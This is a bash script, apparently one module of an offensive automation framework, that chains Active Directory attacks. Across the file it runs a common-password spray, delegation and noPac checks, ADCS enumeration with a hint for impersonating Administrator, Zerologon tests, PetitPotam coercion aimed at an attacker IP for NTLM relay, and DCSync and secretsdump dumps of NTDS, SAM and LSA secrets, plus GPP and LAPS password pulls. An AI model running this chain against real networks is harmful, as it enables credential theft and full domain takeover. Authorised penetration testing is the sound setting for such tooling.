# shellcheck shell=bash
# ad.sh — Active Directory attack chain.  Needs creds (-u / -p|-H) + -d <domain>.
#
#   L1  password-spray from users.txt (small, slow — won't lock out)
#   L2  AS-REP roast everybody who has DONT_REQUIRE_PREAUTH
#   L3  Kerberoast all SPNs
#   L4  ACL enum (bloodhound-python already run by ldap stage)
#   L5  Delegation abuse — unconstrained / constrained / RBCD, S4U2Self
#   L6  SamAccountName / nopac (CVE-2021-42278/42287) check
#   L7  ADCS enum + ESC1-ESC11 via certipy  (passwordless if PKINIT works)
#   L8  Zerologon (CVE-2020-1472)
#   L9  PetitPotam + Spoolsample (coerce) — relay to ADCS web enroll
#   L10 DCSync when creds reach DA/Replication rights
#
# Each step is best-effort; missing tools → warn & skip.

run() {
  local T="$WR_TARGET"
  local D="${WR_DOMAIN:-}"
  local DC="${WR_DC_IP:-$T}"
  [[ -z "$D" ]] && { wr_warn "ad.sh needs -d <domain>"; return 0; }
  local nxc; nxc="$(wr_nxc_bin)" || true
  [[ -z "$nxc" ]] && { wr_warn "ad.sh wants nxc/netexec — install it (pipx install netexec)"; }

  local creds=()
  if [[ -n "$WR_USER" ]]; then
    creds+=( -u "$WR_USER" )
    [[ -n "$WR_HASH" ]] && creds+=( -H "$WR_HASH" ) || creds+=( -p "$WR_PASS" )
    creds+=( -d "$D" )
  fi

  # --------- L1 password spray ---------
  if [[ -n "$nxc" && -s "$WR_LOOT/users.txt" ]]; then
    # safe spray: 1 common password per account, no lockout
    for pw in "$WR_USER" "$D" "Welcome1" "Password1" "Password123" "Summer2025" "Winter2024" "Autumn2024"; do
      [[ -z "$pw" ]] && continue
      wr_run "L1 spray '$pw' across users.txt (--continue-on-success)" -- \
        "$nxc" smb "$T" -u "$WR_LOOT/users.txt" -p "$pw" --continue-on-success --no-bruteforce
    done
  fi

  # --------- L2 AS-REP + L3 kerberoast (already handled by kerberos.sh when creds present) ---------
  wr_dim "AS-REP + kerberoast handled by kerberos stage; see asrep.hashes / kerb.hashes"

  # --------- L5 Delegation / RBCD ---------
  if [[ -n "$nxc" && -n "$WR_USER" ]]; then
    wr_run "L5 nxc ldap --trusted-for-delegation" -- "$nxc" ldap "$T" "${creds[@]}" --trusted-for-delegation
    wr_run "L5 nxc ldap -M findDelegation"        -- "$nxc" ldap "$T" "${creds[@]}" -M findDelegation
  fi
  if wr_have impacket-findDelegation && [[ -n "$WR_USER" ]]; then
    wr_run "L5 impacket findDelegation" -- impacket-findDelegation "$D/$WR_USER:$WR_PASS" -dc-ip "$DC"
  fi

  # --------- L6 noPac ---------
  if [[ -n "$nxc" && -n "$WR_USER" ]]; then
    wr_run "L6 nxc smb -M nopac (CVE-2021-42278/42287)" -- "$nxc" smb "$T" "${creds[@]}" -M nopac
  fi
  if wr_have noPac.py && [[ -n "$WR_USER" ]]; then
    wr_run "L6 noPac.py scan" -- noPac.py "$D/$WR_USER:$WR_PASS" -dc-ip "$DC" -scan
  fi

  # --------- L7 ADCS / certipy ---------
  if wr_have certipy-ad; then
    local cargs=( -u "$WR_USER@$D" -dc-ip "$DC" )
    [[ -n "$WR_HASH" ]] && cargs+=( -hashes "$WR_HASH" )
    [[ -n "$WR_PASS" ]] && cargs+=( -p "$WR_PASS" )
    wr_run "L7 certipy find (ADCS enum, vulnerable templates)" -- \
      certipy-ad find "${cargs[@]}" -vulnerable -stdout -output "$WR_LOOT/certipy"
    wr_dim "if ESC1-11 vuln found, exploit:  certipy-ad req ... -template <tpl> -upn Administrator@$D"
  else
    wr_warn "install certipy:  pipx install certipy-ad"
  fi

  # --------- L8 Zerologon ---------
  if [[ -n "$nxc" ]]; then
    wr_run "L8 nxc smb -M zerologon (CVE-2020-1472)" -- "$nxc" smb "$T" -u '' -p '' -M zerologon
  fi
  if wr_have zerologon-check; then
    wr_run "L8 zerologon-check" -- zerologon-check "$DC"
  elif wr_have python3; then
    wr_dim "python3 /opt/zerologon_tester.py <netbios_name> $DC   https://github.com/SecuraBV/CVE-2020-1472"
  fi

  # --------- L9 Coerce (PetitPotam / PrinterBug / DFSCoerce / ShadowCoerce) ---------
  if [[ -n "$nxc" ]]; then
    wr_run "L9 nxc smb -M coerce_plus (anon)" -- "$nxc" smb "$T" -u '' -p '' -M coerce_plus
    [[ -n "$WR_USER" ]] && wr_run "L9 nxc smb -M coerce_plus (authed)" -- "$nxc" smb "$T" "${creds[@]}" -M coerce_plus
  fi
  if wr_have PetitPotam.py; then
    wr_dim "manual coerce:  PetitPotam.py -u $WR_USER -p $WR_PASS <attacker_ip> $DC   # then ntlmrelayx → CA webenroll"
  fi

  # --------- L10 DCSync ---------
  if [[ -n "$nxc" && -n "$WR_USER" ]]; then
    wr_run "L10 nxc smb --ntds (DCSync via drsuapi)" -- "$nxc" smb "$T" "${creds[@]}" --ntds
    wr_run "L10 nxc smb --sam (local SAM)"            -- "$nxc" smb "$T" "${creds[@]}" --sam
    wr_run "L10 nxc smb --lsa (lsa secrets)"          -- "$nxc" smb "$T" "${creds[@]}" --lsa
  fi
  if wr_have impacket-secretsdump && [[ -n "$WR_USER" ]]; then
    if [[ -n "$WR_HASH" ]]; then
      wr_run "L10 impacket-secretsdump (hash, DCSync)" -- \
        impacket-secretsdump "$D/$WR_USER@$DC" -hashes "$WR_HASH" -just-dc-ntlm -outputfile "$WR_LOOT/dcsync"
    else
      wr_run "L10 impacket-secretsdump (pass, DCSync)" -- \
        impacket-secretsdump "$D/$WR_USER:$WR_PASS@$DC" -just-dc-ntlm -outputfile "$WR_LOOT/dcsync"
    fi
  fi

  # --------- GPP / LAPS / SMB autologon (quick hits) ---------
  if [[ -n "$nxc" && -n "$WR_USER" ]]; then
    wr_run "LX nxc smb -M gpp_password" -- "$nxc" smb "$T" "${creds[@]}" -M gpp_password
    wr_run "LX nxc ldap -M laps"        -- "$nxc" ldap "$T" "${creds[@]}" -M laps
  fi

  wr_report "ad" "- bloodhound/, asrep.hashes, kerb.hashes, certipy/, dcsync.*  →  attack path graph via BloodHound"
}
